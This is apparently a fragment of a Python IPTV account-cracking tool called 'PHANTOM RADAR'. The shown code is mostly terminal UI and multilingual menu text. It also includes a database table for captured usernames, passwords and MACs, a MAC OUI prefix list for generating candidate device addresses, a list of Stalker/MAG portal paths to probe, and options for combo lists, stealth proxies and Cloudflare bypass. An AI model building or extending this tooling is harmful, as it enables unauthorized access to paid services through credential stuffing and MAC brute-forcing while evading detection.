_DB_PATH = _C.path.join(base_dir(), 'hits.db')

def _db_init():
    try:
        with _DB_LOCK:
            conn = _sqlite3.connect(_DB_PATH)
            cur = conn.cursor()
            cur.execute('''CREATE TABLE IF NOT EXISTS hits (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                ts TEXT, mode TEXT, portal TEXT, username TEXT,
                password TEXT, mac TEXT, expiry TEXT, score INTEGER
            )''')
            conn.commit()
            conn.close()
    except Exception:
        pass

try:
    _db_init()
except Exception:
    pass


def _err_add(line):
    try:
        with _ERR_LOCK:
            _ERR_LOG.append((_time.time(), line))
    except Exception:
        pass


def _err_get():
    try:
        with _ERR_LOCK:
            return list(_ERR_LOG)
    except Exception:
        return []


_ERROR_LOCK = _threading.Lock()


def log_scan_error(portal, category, detail):
    try:
        safe = re.sub(r'[^A-Za-z0-9_.-]', '_', str(portal) or 'unknown')
        fpath = _C.path.join(error_dir(), f'ERRORS_{safe}.txt')
        ts = _dt.datetime.now().strftime('%d.%m.%Y %H:%M:%S')
        with _ERROR_LOCK:
            new = not _C.path.exists(fpath)
            with open(fpath, 'a', encoding='utf-8', errors='ignore') as f:
                if new:
                    f.write('  # ═' * 64 + '\n')
                    f.write('   📡 PHANTOM RADAR — SCAN ERRORS REPORT (Bay: Entertainmet)\n')
                    f.write(f'        SCANNER: {SCANNER_USER}\n')
                    f.write(f'        {AUTHOR_LINE}\n')
                    f.write(f'        PORTAL : {portal}\n')
                    f.write(f'        STARTED: {ts}\n')
                    f.write('  # ═' * 64 + '\n')
                f.write(f'[{ts}] [{category}] {detail}\n')
        try:
            _err_add(f"{category} {str(detail)[:60]}")
        except Exception:
            pass
    except Exception:
        pass


_PAGE_TOTAL = 7
_PAGE_CUR = [0]


def clear_screen():
    try:
        if _C.name == 'nt':
            _C.system('cls')
        else:
            _C.system('clear')
        return
    except Exception:
        pass
    try:
        sys.stdout.write('\x1b[2J\x1b[H\x1b[3J')
        try:
            rows = screen_rows()
        except Exception:
            rows = 30
        sys.stdout.write('\n' * (rows + 2))
        sys.stdout.write('\x1b[H')
        sys.stdout.flush()
    except Exception:
        pass


def _page_header(title, subtitle=""):
    try:
        clear_screen()
    except Exception:
        pass
    try:
        _PAGE_CUR[0] = ((_PAGE_CUR[0]) % _PAGE_TOTAL) + 1
    except Exception:
        _PAGE_CUR[0] = 1

    s = SYM
    W = min(78, max(40, screen_cols() - 2))
    safe_print(f"{BLU}{s['tl']}{s['h'] * W}{s['tr']}{RST}")

    hdr = f"  PAGE {_PAGE_CUR[0]}/{_PAGE_TOTAL}   {title}"
    safe_print(f"{BLU}{s['v']}{RST}{_pad(hdr, W)}{BLU}{s['v']}{RST}")

    if subtitle:
        safe_print(f"{BLU}{s['v']}{RST}{_pad('  ' + subtitle, W)}{BLU}{s['v']}{RST}")

    safe_print(f"{BLU}{s['lt']}{s['d_h'] * W}{s['rt']}{RST}")
    safe_print("")


def _page_footer(msg="Press ENTER to continue..."):
    s = SYM
    W = min(78, max(40, screen_cols() - 2))
    safe_print(f"\n{BLU}{s['lt']}{s['d_h'] * W}{s['rt']}{RST}")
    try:
        safe_input(f"{GOLD}{s['bullet']} {msg}{RST}")
    except Exception:
        pass


def _page_footer_back(msg="Press ENTER to continue, or 'b' to go BACK..."):
    s = SYM
    W = min(78, max(40, screen_cols() - 2))
    safe_print(f"\n{BLU}{s['lt']}{s['d_h'] * W}{s['rt']}{RST}")
    safe_print(f"{BLU}{s['v']}{RST} {GRN}[ENTER]{RST} Continue   {GOLD}[b]{RST} Back   {RED}[x]{RST} Abort wizard"
               f"{' ' * max(1, W - 46)}{BLU}{s['v']}{RST}")
    safe_print(f"{BLU}{s['bl']}{s['h'] * W}{s['br']}{RST}")
    try:
        raw = safe_input(f"{GOLD}{s['bullet']} {msg}{RST}").strip().lower()
    except Exception:
        raw = ''
    if raw == 'b':
        return 'back'
    if raw == 'x':
        return 'abort'
    return 'next'


def safe_print(*a, **k):
    try:
        print(*a, **k)
    except Exception:
        try:
            print(_strip(' '.join(str(x) for x in a)))
        except Exception:
            pass


def safe_input(p=''):
    _IN_DIALOG.set()
    try:
        return input(p)
    except (EOFError, KeyboardInterrupt):
        return ''
    except Exception:
        return ''
    finally:
        _IN_DIALOG.clear()


def _military_clock():
    try:
        now = _dt.datetime.now()
        try:
            aware = now.astimezone()
        except Exception:
            aware = now
        tzname = ''
        try:
            tzinfo = getattr(aware, 'tzinfo', None)
            if tzinfo is not None:
                tzname = (
                    tzinfo.tzname(aware) or '') if hasattr(
                    tzinfo, 'tzname') else ''
        except Exception:
            tzname = ''
        if not tzname:
            tzname = _time.tzname[0] if _time.tzname else 'LOCAL'
        off_s = ''
        try:
            off = aware.utcoffset() if hasattr(aware, 'utcoffset') else None
            if off is not None:
                total = int(off.total_seconds())
                sign = '+' if total >= 0 else '-'
                total = abs(total)
                off_s = f"UTC{sign}{total // 3600:02d}:{(total % 3600) // 60:02d}"
        except Exception:
            off_s = ''
        return now.strftime('%H:%M:%S'), tzname[:14], off_s
    except Exception:
        return '--:--:--', 'LOCAL', ''


def _fmt_time(s):
    try:
        s = max(0, int(s))
        return f"{s // 3600:02d}:{(s % 3600) // 60:02d}:{s % 60:02d}"
    except Exception:
        return "00:00:00"


def _calculate_eta(checked, total, elapsed):
    try:
        if checked <= 0 or total <= 0 or elapsed <= 0:
            return "—:—:—"
        remaining = total - checked
        if remaining <= 0:
            return "00:00:00"
        rate = checked / float(elapsed)
        if rate <= 0:
            return "—:—:—"
        eta = int(remaining / rate)
        if eta > 86400 * 7:
            return "> 7d"
        if eta > 86400:
            return f">{eta // 86400}d"
        return _fmt_time(eta)
    except Exception:
        return "—:—:—"


def _hbar(p, L=18, fill=None, empty=None):
    try:
        fill = fill or SYM['bar_full']
        empty = empty or SYM['bar_empty']
        L = max(1, int(L))
        p = max(0.0, min(1.0, p))
        n = int(round(L * p))
        return fill * n + empty * (L - n)
    except Exception:
        return ''


def _mini_gauge(p, L=12):
    try:
        L = max(1, int(L))
        p = max(0.0, min(1.0, p))
        n = int(round(L * p))
        out = []
        for i in range(L):
            if i < n:
                out.append(
                    SYM['bar_full'] if i < L *
                    0.4 else (
                        SYM['bar_mid'] if i < L *
                        0.75 else SYM['bar_low']))
            else:
                out.append(SYM['bar_empty'])
        return ''.join(out)
    except Exception:
        return ''


def _big_progress_bar(checked, total, width=60, filled=None, empty=None):
    try:
        pct = (checked / float(total)) if total > 0 else 0.0
        pct = max(0.0, min(1.0, pct))
        w = max(4, int(width))
        n = int(round(w * pct))
        fb = filled or SYM['bar_full']
        eb = empty or SYM['bar_empty']
        return (fb * n + eb * (w - n)), pct
    except Exception:
        return (SYM['bar_empty'] * 20), 0.0


def _panel(title, rows, w, tc=ICE, bc=BLU):
    s = SYM
    inner = max(4, int(w) - 2)
    out = []
    if title:
        t = f" {tc}{title}{bc} "
        pad = max(0, inner - 2 - _vlen(t))
        out.append(
            f"{bc}{s['d_tl']}{s['d_h']}{t}{s['d_h'] * pad}{s['d_tr']}{RST}")
    else:
        out.append(f"{bc}{s['d_tl']}{s['d_h'] * inner}{s['d_tr']}{RST}")
    for r in rows:
        out.append(f"{bc}{s['d_v']}{RST}{_pad(r, inner)}{bc}{s['d_v']}{RST}")
    out.append(f"{bc}{s['d_bl']}{s['d_h'] * inner}{s['d_br']}{RST}")
    return out


def _kv_row(k, v, vc=SKY, kw=8, total=None):
    s = f" {WHT}{k:<{kw}}{RST}{vc}{v}{RST}"
    if total is not None:
        s = _pad(s, total)
    return s


def _radio_btn(label, hotkey, color=GOLD, active=False):
    pre = f"{INV}{color}" if active else f"{color}"
    return f"{pre}[{hotkey} {label}]{RST}"


def _radio_bar_lines(total_w):
    try:
        st = STATE.copy()
    except Exception:
        st = {}
    delay_ms = st.get('delay_ms', 0)
    thr = st.get('threads', 24)
    ptype = st.get('proxy_type', 'mixed')
    pon = st.get('proxy_on', False)
    hl = st.get('hit_limit', 0)
    auto_sv = st.get('auto_save', True)
    muted = st.get('sound_muted', False)
    radar_on = st.get('radar_beep_enabled', True)
    scan_mode = st.get('scan_mode', 'm3u')
    delay_l = f"{delay_ms}ms" if delay_ms < 1000 else f"{delay_ms / 1000:.0f}s"
    mute_lbl = 'UNMUTE' if muted else 'MUTE'
    radar_lbl = f"RADAR:{'ON' if radar_on else 'OFF'}"
    mode_lbl = 'MAC' if scan_mode == 'mac' else (
        'BOTH' if scan_mode == 'both' else 'M3U')
    return [
        "  " + " ".join((
            _radio_btn('FIRE', 'S', GRN),
            _radio_btn('STBY', 'P', GOLD),
            _radio_btn('ABRT', 'X', RED),
            _radio_btn('CONT', 'C', CYAN),
            _radio_btn('REST', 'G', ICE),
            _radio_btn('EXIT', 'Q', RED),
        )),
        "  " + " ".join((
            _radio_btn('THR', 'T', CYAN),
            _radio_btn('DLY', 'D', ORG),
            _radio_btn('HIT', 'L', LIM),
            _radio_btn('PT', 'Y', MAG),
            _radio_btn('PX', 'U', SKY),
            _radio_btn('ASv', 'V', GRN),
        )),
        "  " + " ".join((
            _radio_btn('ALP', '1', RED),
            _radio_btn('BRV', '2', BLU),
            _radio_btn('CHR', '3', GOLD),
            _radio_btn('MOD', '4', MAG),
            _radio_btn('DNS', 'K', GRN),
            _radio_btn('HNT', 'H', MAG),
            _radio_btn('MUT', 'M', SKY),
            _radio_btn('RDR', 'R', ICE),
        )),
        "  " + " ".join((
            _radio_btn('MACGEN', 'Z', MAG),
            _radio_btn('GEN-TOG', 'W', ORG),
            _radio_btn('HITS', 'O', GRN),
            _radio_btn('ERRS', 'E', GOLD),
        )),
    ]


def _radio_bar_panel(total_w):
    s = SYM
    try:
        btns = _radio_bar_lines(max(10, total_w - 4))
        maxw = max((_vlen(b) for b in btns), default=30)
        panel_w = max(min(total_w, maxw + 4), 30)
    except Exception:
        btns = ["  [S FIRE]"]
        panel_w = 30
    out = []
    title = " ⚡ RADIO CONTROLS ⚡ "
    tl = max(0, panel_w - 2 - _vlen(title))
    out.append(
        f"{BLU}{s['d_tl']}{s['d_h']}{ICE}{title}{BLU}{s['d_h'] * tl}{s['d_tr']}{RST}"
        )
            
    for b in btns:
        out.append(
            f"{BLU}{s['d_v']}{RST}{_pad(b, panel_w - 2)}{BLU}{s['d_v']}{RST}"
            )
                
    return out


_KEYS = _queue.Queue()
_KEY_THREAD_STARTED = [False]
_TERMIOS_SAVED = [None]
_BUTTON_FLASH = {}


def _flash_button(key, secs=1.2):
    try:
        _BUTTON_FLASH[key] = _time.time() + secs
    except Exception:
        pass


def _button_active(key):
    try:
        return _time.time() < _BUTTON_FLASH.get(key, 0)
    except Exception:
        return False


def _menu_box(title, items, footer=None, w=None):
    if w is None:
        w = min(78, max(40, screen_cols() - 2))
    s = SYM
    safe_print(f"\n{BLU}{s['tl']}{s['h'] * w}{s['tr']}{RST}")
    safe_print(
        f"{BLU}{s['v']}{RST} {ICE}{s['bullet']} {title}{RST}{' ' * max(1, w - 4 - _vlen(title))}{BLU}{s['v']}{RST}"
        )

           
    for key, label, info in items:
        left = f" {GOLD}[{key:>3}]{RST} {label}"
        right = f"{DIM}{info}{RST}" if info else ''
        used = _vlen(left) + _vlen(right)
        gap = max(1, w - used - 2)
        safe_print(
            f"{BLU}{s['v']}{RST}{left}{' ' * gap}{right} {BLU}{s['v']}{RST}"
            )
               
        safe_print(
            f"{BLU}{s['v']}{RST} {DIM}{_pad(footer, w - 3)}{RST}{BLU}{s['v']}{RST}"
            )
                

def ask_int(prompt, default, lo=None, hi=None):
    try:
        raw = safe_input(
            f"{BLU}{SYM['bullet']} {prompt} {DIM}[{default}]{RST}: ").strip()
        if raw.lower() == 'b':
            return default
        v = int(raw) if raw else default
    except Exception:
        v = default
    if lo is not None and v < lo:
        v = lo
    if hi is not None and v > hi:
        v = hi
    return v


def ask_yes(prompt, default=True):
    try:
        d = 'Y/n' if default else 'y/N'
        raw = safe_input(
            f"{BLU}{SYM['bullet']} {prompt} {DIM}[{d}]{RST}: ").strip().lower()
        if not raw:
            return default
        if raw == 'b':
            return default
        return raw in ('y', 'yes', '1', 'true')
    except Exception:
        return default


# ── MAC ──
MAC_OUI_PREFIXES = ['00:1A:79', '00:1B:79', '00:1C:19', '00:1E:B8', '00:2A:79', '00:2B:7F',
                    '00:9C:02', '00:AB:F2', '00:1F:9F', '00:22:6B', '00:26:5A', '00:A1:79', '1A:00:FB', 'D4:CF:F9',
                    '33:44:CF', '10:27:BE', 'A0:BB:3E', '04:D6:AA', '11:33:01', '55:93:EA', '44:55:66', 'AA:BB:CC',
                    'F0:23:B9', '1C:7E:E5', 'C4:4E:AC', 'C8:3A:35', 'BC:8B:EB', 'B0:00:00', 'FE:00:00', '1A:00:6A',
                    '27:BE:2E', '02:0E:CE']
MAC_PORTAL_PATHS = [
    ('portal.php', 'MAG / Standard'), ('server/load.php', 'Stalker'),
    ('stalker_portal/server/load.php',
     'Pandora'), ('portalstb/portal.php', 'PortalSTB'),
    ('maglove/portal.php', 'MagLove'), ('c/server/load.php',
                                        'XUI'), ('c/portal.php', 'XUI-Alt'),
    ('magportal/portal.php', 'MagPortal'), ('powerfull/portal.php', 'Powerfull'),
    ('magaccess/portal.php', 'MagAccess'), ('ministra/portal.php', 'Ministra'),
    ('delko/portal.php', 'Delko'), ('k/portal.php', 'K-Portal')]
MAC_FAST_PATHS = [
    'portal.php',
    'server/load.php',
    'stalker_portal/server/load.php',
    'c/portal.php']

# ── LANGUAGE SYSTEM ──
LANGUAGES = ['English', 'Deutsch', 'Español', 'العربية', 'Türkçe']
LANG_CODES = {
    'English': 'en',
    'Deutsch': 'de',
    'Español': 'es',
    'العربية': 'ar',
    'Türkçe': 'tr'}
_LANG_IDX = [0]
_TRANSLATIONS = {
    'en': {
        'fire': '▶ FIRE', 'standby': '⏸ STAND-BY', 'abort': '⏹ ABORT', 'resume': '▶▶ RESUME',
        'open_hits': '📁 OPEN HITS', 'mac_hits': '🪖 MAC HITS', 'export_log': '📤 EXPORT LOG',
        'port_scan': '🔍 PORT SCAN', 'auto_combo': '🎯 AUTO COMBO', 'apply': '⚙ APPLY',
        'update': '🔄 UPDATE', 'mute': '🔇 MUTE', 'unmute': '🔊 UNMUTE', 'clear': '✖ CLEAR', 'exit': '🚪 EXIT',
        'mission_control': '🎯 MISSION CONTROL', 'target_portal': 'TARGET PORTAL / HOST',
        'check_enemy': '⚡ CHECK ENEMY STATUS (DNS)', 'settings': '⚙ SETTINGS',
        'combo_teams': '✚ COMBO TEAMS', 'saved_servers': '📚 SAVED SERVERS',
        'proxy_slots': '🎖 STEALTH PROXY SLOTS (5× .txt)', 'converter': '🔄 MAC ↔ M3U CONVERTER',
        'stealth_assets': '🛰 STEALTH ASSETS (PROXIES)', 'cloudscraper': '☁ CLOUDSCRAPER',
        'm3u_checker': '🔍 M3U CHECKER + DNS INTEL', 'battle_stats': '📊 BATTLE STATISTICS',
        'radar': '🎯 FIGHTER-JET RADAR — LIVE', 'scan_progress': '📡 SCAN PROGRESS & LIVE INFO',
        'battle_log': '📡 BATTLE LOG — LIVE FEED', 'combo_live': '🎯 COMBO LIVE FEED',
        'mac_live': '🪖 MAC LIVE FEED', 'live_errors': '⚠ LIVE ERRORS', 'orders': '🎖 MILITARY ORDERS',
        'hits': 'ENEMIES FOUND', 'checked': 'TARGETS SCANNED', 'errors': 'ERRORS',
        'status_code': 'STATUS CODE', 'current': 'CURRENT', 'uptime': 'UPTIME',
        'cpm': 'CHECKS PER MINUTE', 'progress': 'PROGRESS', 'scan_mode': 'SCAN MODE',
        'soldiers': 'SOLDIERS (THREADS)', 'hit_limit': 'HIT LIMIT (0 = UNLIMITED)',
        'delay': 'DELAY (ms)', 'user_name': 'SCANNER USER NAME', 'language': 'LANGUAGE',
        'mac_types': 'MAC TYPES TO SCAN', 'mac_paths': 'MAC PATHS TO TRY',
        'live_threads': 'LIVE THREADS', 'live_delay': 'LIVE DELAY (ms)',
        'dns_panel_a': '🎯 TARGET A — DNS / M3U', 'dns_panel_b': '🎯 TARGET B — DNS / MAC',
        'save_current': '★ SAVE CURRENT', 'refresh': '↻ REFRESH', 'delete': '✖ DEL',
        'load': '⤓ LOAD', 'status_online': 'ONLINE', 'status_offline': 'OFFLINE',
        'status_unknown': 'UNKNOWN', 'scan_this': 'SCAN THIS', 'new_dns': 'NEW DNS (unsaved)',
        'vpn': '🛡 VIRTUAL VPN (country tunnel)', 'wizard': '🎓 WIZARD',
        'compact': '📦 COMPACT HITS (counts + flags only, no channel names)',
        'mac_combo_teams': '🪖 MAC COMBO TEAMS',
    },
    'de': {
        'fire': '▶ FEUER', 'standby': '⏸ BEREIT', 'abort': '⏹ ABBRUCH', 'resume': '▶▶ FORTSETZEN',
        'open_hits': '📁 TREFFER ÖFFNEN', 'mac_hits': '🪖 MAC TREFFER', 'export_log': '📤 LOG EXPORT',
        'port_scan': '🔍 PORT-SCAN', 'auto_combo': '🎯 AUTO COMBO', 'apply': '⚙ ANWENDEN',
        'update': '🔄 UPDATE', 'mute': '🔇 STUMM', 'unmute': '🔊 TON AN', 'clear': '✖ LÖSCHEN', 'exit': '🚪 BEENDEN',
        'mission_control': '🎯 MISSION CONTROL', 'target_portal': 'ZIEL-PORTAL / HOST',
        'check_enemy': '⚡ FEIND-STATUS PRÜFEN (DNS)', 'settings': '⚙ EINSTELLUNGEN',
        'combo_teams': '✚ COMBO TEAMS', 'saved_servers': '📚 GESPEICHERTE SERVER',
        'proxy_slots': '🎖 STEALTH-PROXY-SLOTS', 'converter': '🔄 MAC ↔ M3U KONVERTER',
        'stealth_assets': '🛰 STEALTH ASSETS (PROXIES)', 'cloudscraper': '☁ CLOUDSCRAPER',
        'm3u_checker': '🔍 M3U CHECKER + DNS INTEL', 'battle_stats': '📊 KAMPFSTATISTIK',
        'radar': '🎯 KAMPFJET-RADAR — LIVE', 'scan_progress': '📡 SCAN-FORTSCHRITT',
        'battle_log': '📡 KAMPFPROTOKOLL', 'combo_live': '🎯 COMBO LIVE-FEED',
        'mac_live': '🪖 MAC LIVE-FEED', 'live_errors': '⚠ LIVE FEHLER', 'orders': '🎖 MILITÄRBEFEHLE',
        'hits': 'FEINDE GEFUNDEN', 'checked': 'ZIELE GEPRÜFT', 'errors': 'FEHLER',
        'status_code': 'STATUSCODE', 'current': 'AKTUELL', 'uptime': 'LAUFZEIT',
        'cpm': 'PRÜFUNGEN PRO MINUTE', 'progress': 'FORTSCHRITT', 'scan_mode': 'SCAN-MODUS',
        'soldiers': 'SOLDATEN (THREADS)', 'hit_limit': 'TREFFER-LIMIT (0 = UNBEGRENZT)',
        'delay': 'VERZÖGERUNG (ms)', 'user_name': 'SCANNER-BENUTZERNAME', 'language': 'SPRACHE',
        'mac_types': 'MAC-TYPEN ZUM SCANNEN', 'mac_paths': 'MAC-PFADE',
        'live_threads': 'LIVE THREADS', 'live_delay': 'LIVE VERZÖGERUNG (ms)',
        'dns_panel_a': '🎯 ZIEL A (DNS / M3U)', 'dns_panel_b': '🎯 ZIEL B (DNS / MAC)',
        'save_current': '★ AKTUELLES SPEICHERN', 'refresh': '↻ AKTUALISIEREN', 'delete': '✖ LÖSCHEN',
        'load': '⤓ LADEN', 'status_online': 'ONLINE', 'status_offline': 'OFFLINE',
        'status_unknown': 'UNBEKANNT', 'scan_this': 'DIESES SCANNEN', 'new_dns': 'NEUES DNS',
        'vpn': '🛡 VIRTUELLES VPN (Ländertunnel)', 'wizard': '🎓 ASSISTENT',
        'compact': '📦 KOMPAKTE TREFFER (nur Zähler + Flaggen, keine Kanalnamen)',
        'mac_combo_teams': '🪖 MAC COMBO TEAMS',
    },
    'es': {
        'fire': '▶ FUEGO', 'standby': '⏸ ESPERA', 'abort': '⏹ ABORTAR', 'resume': '▶▶ REANUDAR',
        'open_hits': '📁 ABRIR ÉXITOS', 'mac_hits': '🪖 MAC ÉXITOS', 'export_log': '📤 EXPORTAR LOG',
        'port_scan': '🔍 ESCANEO PUERTOS', 'auto_combo': '🎯 AUTO COMBO', 'apply': '⚙ APLICAR',
        'update': '🔄 ACTUALIZAR', 'mute': '🔇 SILENCIO', 'unmute': '🔊 SONIDO', 'clear': '✖ LIMPIAR', 'exit': '🚪 SALIR',
        'mission_control': '🎯 CONTROL DE MISIÓN', 'target_portal': 'PORTAL OBJETIVO',
        'check_enemy': '⚡ VERIFICAR ESTADO (DNS)', 'settings': '⚙ AJUSTES',
        'combo_teams': '✚ EQUIPOS COMBO', 'saved_servers': '📚 SERVIDORES GUARDADOS',
        'proxy_slots': '🎖 RANURAS PROXY', 'converter': '🔄 CONVERSOR MAC ↔ M3U',
        'stealth_assets': '🛰 ACTIVOS SIGILOSOS', 'cloudscraper': '☁ CLOUDSCRAPER',
        'm3u_checker': '🔍 VERIFICADOR M3U + DNS', 'battle_stats': '📊 ESTADÍSTICAS',
        'radar': '🎯 RADAR DE CAZA — EN VIVO', 'scan_progress': '📡 PROGRESO DE ESCANEO',
        'battle_log': '📡 REGISTRO DE BATALLA', 'combo_live': '🎯 COMBO EN VIVO',
        'mac_live': '🪖 MAC EN VIVO', 'live_errors': '⚠ ERRORES EN VIVO', 'orders': '🎖 ÓRDENES',
        'hits': 'OBJETIVOS ENCONTRADOS', 'checked': 'OBJETIVOS ESCANEADOS', 'errors': 'ERRORES',
        'status_code': 'CÓDIGO ESTADO', 'current': 'ACTUAL', 'uptime': 'TIEMPO ACTIVO',
        'cpm': 'CHEQUEOS POR MINUTO', 'progress': 'PROGRESO', 'scan_mode': 'MODO ESCANEO',
        'soldiers': 'SOLDADOS (HILOS)', 'hit_limit': 'LÍMITE (0 = ILIMITADO)',
        'delay': 'RETRASO (ms)', 'user_name': 'NOMBRE DEL ESCÁNER', 'language': 'IDIOMA',
        'mac_types': 'TIPOS DE MAC', 'mac_paths': 'RUTAS MAC',
        'live_threads': 'HILOS EN VIVO', 'live_delay': 'RETRASO EN VIVO (ms)',
        'dns_panel_a': '🎯 OBJETIVO A (DNS / M3U)', 'dns_panel_b': '🎯 OBJETIVO B (DNS / MAC)',
        'save_current': '★ GUARDAR', 'refresh': '↻ ACTUALIZAR', 'delete': '✖ BORRAR',
        'load': '⤓ CARGAR', 'status_online': 'EN LÍNEA', 'status_offline': 'FUERA DE LÍNEA',
        'status_unknown': 'DESCONOCIDO', 'scan_this': 'ESCANEAR ESTE', 'new_dns': 'NUEVO DNS',
        'vpn': '🛡 VPN VIRTUAL (túnel de país)', 'wizard': '🎓 ASISTENTE',
        'compact': '📦 ÉXITOS COMPACTOS (solo contadores + banderas)',
        'mac_combo_teams': '🪖 EQUIPOS COMBO MAC',
    },
    'ar': {
        'fire': '▶ إطلاق', 'standby': '⏸ استعداد', 'abort': '⏹ إلغاء', 'resume': '▶▶ استئناف',
        'open_hits': '📁 فتح الإصابات', 'mac_hits': '🪖 إصابات MAC', 'export_log': '📤 تصدير السجل',
        'port_scan': '🔍 مسح المنافذ', 'auto_combo': '🎯 تلقائي', 'apply': '⚙ تطبيق',
        'update': '🔄 تحديث', 'mute': '🔇 كتم', 'unmute': '🔊 إلغاء الكتم', 'clear': '✖ مسح', 'exit': '🚪 خروج',
        'mission_control': '🎯 مركز التحكم', 'target_portal': 'البوابة المستهدفة',
        'check_enemy': '⚡ فحص حالة العدو (DNS)', 'settings': '⚙ الإعدادات',
        'combo_teams': '✚ فرق Combo', 'saved_servers': '📚 السيرفرات المحفوظة',
        'proxy_slots': '🎖 خانات البروكسي', 'converter': '🔄 محول MAC ↔ M3U',
        'stealth_assets': '🛰 أصول التخفي', 'cloudscraper': '☁ CloudScraper',
        'm3u_checker': '🔍 فاحص M3U + DNS', 'battle_stats': '📊 إحصائيات المعركة',
        'radar': '🎯 رادار المعركة — مباشر', 'scan_progress': '📡 تقدم المسح',
        'battle_log': '📡 سجل المعركة', 'combo_live': '🎯 Combo المباشر',
        'mac_live': '🪖 MAC المباشر', 'live_errors': '⚠ أخطاء مباشرة', 'orders': '🎖 الأوامر العسكرية',
        'hits': 'الأهداف المكشوفة', 'checked': 'الأهداف المفحوصة', 'errors': 'أخطاء',
        'status_code': 'رمز الحالة', 'current': 'الحالي', 'uptime': 'مدة التشغيل',
        'cpm': 'فحوصات في الدقيقة', 'progress': 'تقدم', 'scan_mode': 'وضع المسح',
        'soldiers': 'الجنود (الخيوط)', 'hit_limit': 'حد الإصابات (0 = بلا حدود)',
        'delay': 'التأخير (ms)', 'user_name': 'اسم الماسح', 'language': 'اللغة',
        'mac_types': 'أنواع MAC', 'mac_paths': 'مسارات MAC',
        'live_threads': 'الخيوط الحية', 'live_delay': 'التأخير الحي (ms)',
        'dns_panel_a': '🎯 الهدف A (DNS / M3U)', 'dns_panel_b': '🎯 الهدف B (DNS / MAC)',
        'save_current': '★ حفظ الحالي', 'refresh': '↻ تحديث', 'delete': '✖ حذف',
        'load': '⤓ تحميل', 'status_online': 'متصل', 'status_offline': 'غير متصل',
        'status_unknown': 'غير معروف', 'scan_this': 'امسح هذا', 'new_dns': 'DNS جديد',
        'vpn': '🛡 VPN افتراضي (نفق الدولة)', 'wizard': '🎓 معالج',
        'compact': '📦 إصابات مضغوطة (العدّادات + الأعلام فقط)',
        'mac_combo_teams': '🪖 فرق Combo MAC',
    },
    'tr': {
        'fire': '▶ ATEŞ', 'standby': '⏸ BEKLE', 'abort': '⏹ İPTAL', 'resume': '▶▶ DEVAM',
        'open_hits': '📁 İSABETLERİ AÇ', 'mac_hits': '🪖 MAC İSABETLERİ', 'export_log': '📤 LOG DIŞA AKTAR',
        'port_scan': '🔍 PORT TARAMA', 'auto_combo': '🎯 OTOMATİK COMBO', 'apply': '⚙ UYGULA',
        'update': '🔄 GÜNCELLE', 'mute': '🔇 SESSİZ', 'unmute': '🔊 SES AÇ', 'clear': '✖ TEMİZLE', 'exit': '🚪 ÇIKIŞ',
        'mission_control': '🎯 GÖREV KONTROLÜ', 'target_portal': 'HEDEF PORTAL',
        'check_enemy': '⚡ DÜŞMAN DURUMUNU KONTROL ET (DNS)', 'settings': '⚙ AYARLAR',
        'combo_teams': '✚ COMBO TAKIMLARI', 'saved_servers': '📚 KAYITLI SUNUCULAR',
        'proxy_slots': '🎖 GİZLİ PROXY YUVALARI', 'converter': '🔄 MAC ↔ M3U DÖNÜŞTÜRÜCÜ',
        'stealth_assets': '🛰 GİZLİ VARLIKLAR (PROXY)', 'cloudscraper': '☁ CLOUDSCRAPER',
        'm3u_checker': '🔍 M3U DENETLEYİCİ + DNS', 'battle_stats': '📊 SAVAŞ İSTATİSTİKLERİ',
        'radar': '🎯 SAVAŞ UÇAĞI RADARI — CANLI', 'scan_progress': '📡 TARAMA İLERLEMESİ',
        'battle_log': '📡 SAVAŞ KAYDI', 'combo_live': '🎯 COMBO CANLI AKIŞI',
        'mac_live': '🪖 MAC CANLI AKIŞI', 'live_errors': '⚠ CANLI HATALAR', 'orders': '🎖 ASKERİ EMRİLER',
        'hits': 'BULUNAN DÜŞMANLAR', 'checked': 'TARANAN HEDEFLER', 'errors': 'HATALAR',
        'status_code': 'DURUM KODU', 'current': 'GÜNCEL', 'uptime': 'ÇALIŞMA SÜRESİ',
        'cpm': 'DAKİKADA KONTROL', 'progress': 'İLERLEME', 'scan_mode': 'TARAMA MODU',
        'soldiers': 'ASKERLER (THREAD)', 'hit_limit': 'İSABET LİMİTİ (0 = SINIRSIZ)',
        'delay': 'GECİKME (ms)', 'user_name': 'TARAYICI ADI', 'language': 'DİL',
        'mac_types': 'MAC TÜRLERİ', 'mac_paths': 'MAC YOLLARI',
        'live_threads': 'CANLI THREAD', 'live_delay': 'CANLI GECİKME (ms)',
        'dns_panel_a': '🎯 HEDEF A (DNS / M3U)', 'dns_panel_b': '🎯 HEDEF B (DNS / MAC)',
        'save_current': '★ MEVCUT KAYDET', 'refresh': '↻ YENİLE', 'delete': '✖ SİL',
        'load': '⤓ YÜKLE', 'status_online': 'ÇEVRİMİÇİ', 'status_offline': 'ÇEVRİMDIŞI',
        'status_unknown': 'BİLİNMİYOR', 'scan_this': 'BUNU TARA', 'new_dns': 'YENİ DNS',
        'vpn': '🛡 SANAL VPN (ülke tüneli)', 'wizard': '🎓 SİHİRBAZ',
        'compact': '📦 KOMPAKT İSABETLER (sadece sayaç + bayrak)',
        'mac_combo_teams': '🪖 MAC COMBO TAKIMLARI',
    },
}
# ══════════════════════════════════════════════════════════════════
#  NIGHTFALL ELITE — Extended translations
# ══════════════════════════════════════════════════════════════════
_I18N_ELITE = {
    'en': {
        'panel_scanner_identity': '▐ 🪪 SCANNER IDENTITY · LANGUAGE ▌',
        'panel_scanner_identity_c': ' 🪪 SCANNER IDENTITY · LANGUAGE ',
        'panel_targets_dns_cf': '▐ 🎯 TARGETS · DNS · CLOUDFLARE CHECK ▌',
        'panel_proxy_manager': '▐ 🌐 PROXY MANAGER · FETCH · VALIDATE · PRUNE ▌',
        'panel_mac_generator': '▐ 🪖 MAC GENERATOR · MODE · TARGET · OUIs ▌',
        'panel_mac_types': '📋 MAC TYPES · OUIs (click to toggle)',
        'panel_mac_path': '▐ 🪖 MAC PATH / STALKER ▌',
        'panel_proxy_slots_elite': '▐ 🎖 PROXY SLOTS · 5 NIGHTFALL NODES ▌',
        'panel_proxy_slots_elite_c': ' 🎖 PROXY SLOTS · 5 NIGHTFALL NODES ',
        'panel_virtual_vpn': '▐ 🛡 VIRTUAL VPN · COUNTRY TUNNEL ▌',
        'panel_virtual_vpn_c': ' 🛡 VIRTUAL VPN · COUNTRY TUNNEL ',
        'panel_mac_combos_elite': '▐ 🪖 MAC COMBOS · APEX · TITAN · OMEGA ▌',
        'panel_mac_combos_elite_c': ' 🪖 MAC COMBOS · APEX · TITAN · OMEGA ',
